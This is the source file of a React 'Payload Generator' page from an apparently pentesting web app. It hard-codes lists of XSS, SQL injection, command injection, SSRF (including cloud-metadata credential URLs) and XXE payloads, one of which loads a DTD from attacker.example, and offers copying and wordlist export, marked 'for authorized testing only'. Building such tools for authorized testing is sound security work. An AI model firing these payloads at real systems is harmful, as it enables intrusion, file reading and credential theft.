'use client';

import { useMemo, useState } from 'react';
import { Code, Copy, CheckCircle, AlertTriangle, Download } from 'lucide-react';
import { base64Encode, copyToClipboard, htmlEncode, urlEncode } from '@/lib/utils';

type VulnCategory = 'xss' | 'sqli' | 'cmdi' | 'ssrf' | 'xxe';
type PayloadContext = 'generic' | 'attribute' | 'json' | 'xml';
type EncodingTransform = 'raw' | 'url' | 'base64' | 'html';

const CONTEXT_PAYLOADS: Record<VulnCategory, Record<PayloadContext, string[]>> = {
  xss: {
    generic: [
      '<script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '"><script>alert(document.domain)</script>',
      '<svg/onload=alert(1)>',
      '{{constructor.constructor(\'alert(1)\')()}}',
    ],
    attribute: [
      '" autofocus onfocus="alert(1)',
      '" onmouseover="alert(1)" data-x="',
      '\' onclick=\'alert(1)\' x=\'',
      'javascript:alert(1)',
      '" style="animation-name:x" onanimationstart="alert(1)',
    ],
    json: [
      '"}</script><script>alert(1)</script>',
      '\\";alert(1);//',
      '"},"x":(alert(1))//',
    ],
    xml: [
      '<script xmlns="http://www.w3.org/1999/xhtml">alert(1)</script>',
      '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>',
    ],
  },
  sqli: {
    generic: [
      "' OR '1'='1' --",
      "' OR 1=1--",
      "admin'--",
      "' UNION SELECT null, username, password FROM users--",
      "' AND SLEEP(5)--",
    ],
    attribute: [
      '" OR "1"="1" --',
      '1 OR 1=1',
      "') OR ('1'='1",
    ],
    json: [
      '{"$ne": null}',
      '{"$gt": ""}',
      'admin" OR "1"="1',
    ],
    xml: [
      "1' AND extractvalue(1,concat(0x7e,version()))--",
      "1' UNION SELECT '<x/>'--",
    ],
  },
  cmdi: {
    generic: [
      '; id',
      '| cat /etc/passwd',
      '`whoami`',
      '$(id)',
      '& whoami',
    ],
    attribute: [
      '"; id; echo "',
      '\'; uname -a; \'',
    ],
    json: [
      '$(whoami)',
      '`id`',
    ],
    xml: [
      '$(cat /etc/hostname)',
    ],
  },
  ssrf: {
    generic: [
      'http://127.0.0.1:8080',
      'http://[::1]:80/',
      'http://169.254.169.254/latest/meta-data/',
      'http://2130706433/',
      'http://127.0.0.1.nip.io/',
    ],
    attribute: [
      'http://metadata.google.internal/computeMetadata/v1/',
      'http://0.0.0.0:80/',
    ],
    json: [
      '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
      '{"webhook":"http://127.0.0.1:6379/"}',
    ],
    xml: [
      '<!DOCTYPE foo [ <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/"> ]><foo>&ssrf;</foo>',
    ],
  },
  xxe: {
    generic: [
      '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><foo>&xxe;</foo>',
      '<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://attacker.example/evil.dtd"> %xxe; ]>',
      '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><root>&test;</root>',
    ],
    attribute: [
      '<!DOCTYPE r [<!ENTITY a SYSTEM "file:///etc/hostname">]><r attr="&a;"/>',
    ],
    json: [
      '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
    ],
    xml: [
      '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>',
    ],
  },
};

export default function PayloadGenerator() {
  const [type, setType] = useState<VulnCategory>('xss');
  const [context, setContext] = useState<PayloadContext>('generic');
  const [transform, setTransform] = useState<EncodingTransform>('raw');
  const [copiedIdx, setCopiedIdx] = useState<number | null>(null);

  const payloads = useMemo(() => {
    const rawList = CONTEXT_PAYLOADS[type][context] ?? CONTEXT_PAYLOADS[type].generic;
    return rawList.map((p) => {
      switch (transform) {
        case 'url':
          return urlEncode(p);
        case 'base64':
          return base64Encode(p);
        case 'html':
          return htmlEncode(p);
        default:
          return p;
      }
    });
  }, [type, context, transform]);

  const handleCopy = async (payload: string, idx: number) => {
    try {
      await copyToClipboard(payload);
      setCopiedIdx(idx);
      setTimeout(() => setCopiedIdx(null), 1800);
    } catch {
      // Ignore
    }
  };

  const exportWordlist = () => {
    const blob = new Blob([payloads.join('\n') + '\n'], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = `${type}-${context}-${transform}-wordlist.txt`;
    link.click();
    URL.revokeObjectURL(url);
  };

  return (
    <div className="space-y-6">
      <div>
        <h1 className="text-2xl font-bold text-white mb-2">Payload Generator</h1>
        <p className="text-gray-400">
          Generate context-aware security testing payloads and export fuzzing wordlists.{' '}
          <span className="text-cyber-warning">For authorized testing only.</span>
        </p>
      </div>

      <div className="cyber-panel p-6">
        <div className="grid grid-cols-1 md:grid-cols-3 gap-4 mb-6">
          <div>
            <label className="text-xs font-mono text-cyber-secondary mb-2 block">VULNERABILITY TYPE</label>
            <select
              value={type}
              onChange={(e) => setType(e.target.value as VulnCategory)}
              className="cyber-input w-full"
            >
              <option value="xss">Cross-Site Scripting (XSS)</option>
              <option value="sqli">SQL Injection (SQLi)</option>
              <option value="cmdi">Command Injection</option>
              <option value="ssrf">Server-Side Request Forgery (SSRF)</option>
              <option value="xxe">XML External Entity (XXE)</option>
            </select>
          </div>
          <div>
            <label className="text-xs font-mono text-cyber-secondary mb-2 block">INJECTION CONTEXT</label>
            <select
              value={context}
              onChange={(e) => setContext(e.target.value as PayloadContext)}
              className="cyber-input w-full"
            >
              <option value="generic">Generic / Body</option>
              <option value="attribute">HTML / Tag Attribute</option>
              <option value="json">JSON Payload</option>
              <option value="xml">XML / SVG Node</option>
            </select>
          </div>
          <div>
            <label className="text-xs font-mono text-cyber-secondary mb-2 block">ENCODING TRANSFORM</label>
            <select
              value={transform}
              onChange={(e) => setTransform(e.target.value as EncodingTransform)}
              className="cyber-input w-full"
            >
              <option value="raw">Raw (Unencoded)</option>
              <option value="url">URL Encoded</option>
              <option value="base64">Base64</option>
              <option value="html">HTML Entities</option>
            </select>
          </div>
        </div>

        <div className="flex justify-end mb-4">
          <button type="button" onClick={exportWordlist} className="cyber-btn-secondary py-2 px-3 text-xs">
            <Download className="w-3.5 h-3.5" /> Export Wordlist (.txt)
          </button>
        </div>

        <div className="space-y-3">
          {payloads.map((payload, idx) => (
            <div
              key={idx}
              className="flex items-center gap-3 p-3 rounded bg-cyber-black border border-cyber-border group hover:border-cyber-primary/50 transition-colors"
            >
              <Code className="w-4 h-4 text-cyber-primary flex-shrink-0" />
              <code className="flex-1 text-sm font-mono text-cyber-secondary break-all">{payload}</code>
              <button
                type="button"
                onClick={() => handleCopy(payload, idx)}
                className="p-2 hover:bg-cyber-border rounded transition-colors flex-shrink-0"
                title="Copy payload"
              >
                {copiedIdx === idx ? (
                  <CheckCircle className="w-4 h-4 text-cyber-primary" />
                ) : (
                  <Copy className="w-4 h-4 text-gray-400" />
                )}
              </button>
            </div>
          ))}
        </div>

        <div className="mt-6 p-4 rounded bg-cyber-warning/10 border border-cyber-warning/30 flex items-start gap-3">
          <AlertTriangle className="w-5 h-5 text-cyber-warning flex-shrink-0 mt-0.5" />
          <div>
            <h4 className="text-sm font-semibold text-cyber-warning mb-1">Authorized Testing Only</h4>
            <p className="text-xs text-gray-400">
              These payloads are strictly for authorized security assessments, bug bounty programs within scope, and defensive WAF validation.
            </p>
          </div>
        </div>
      </div>
    </div>
  );
}
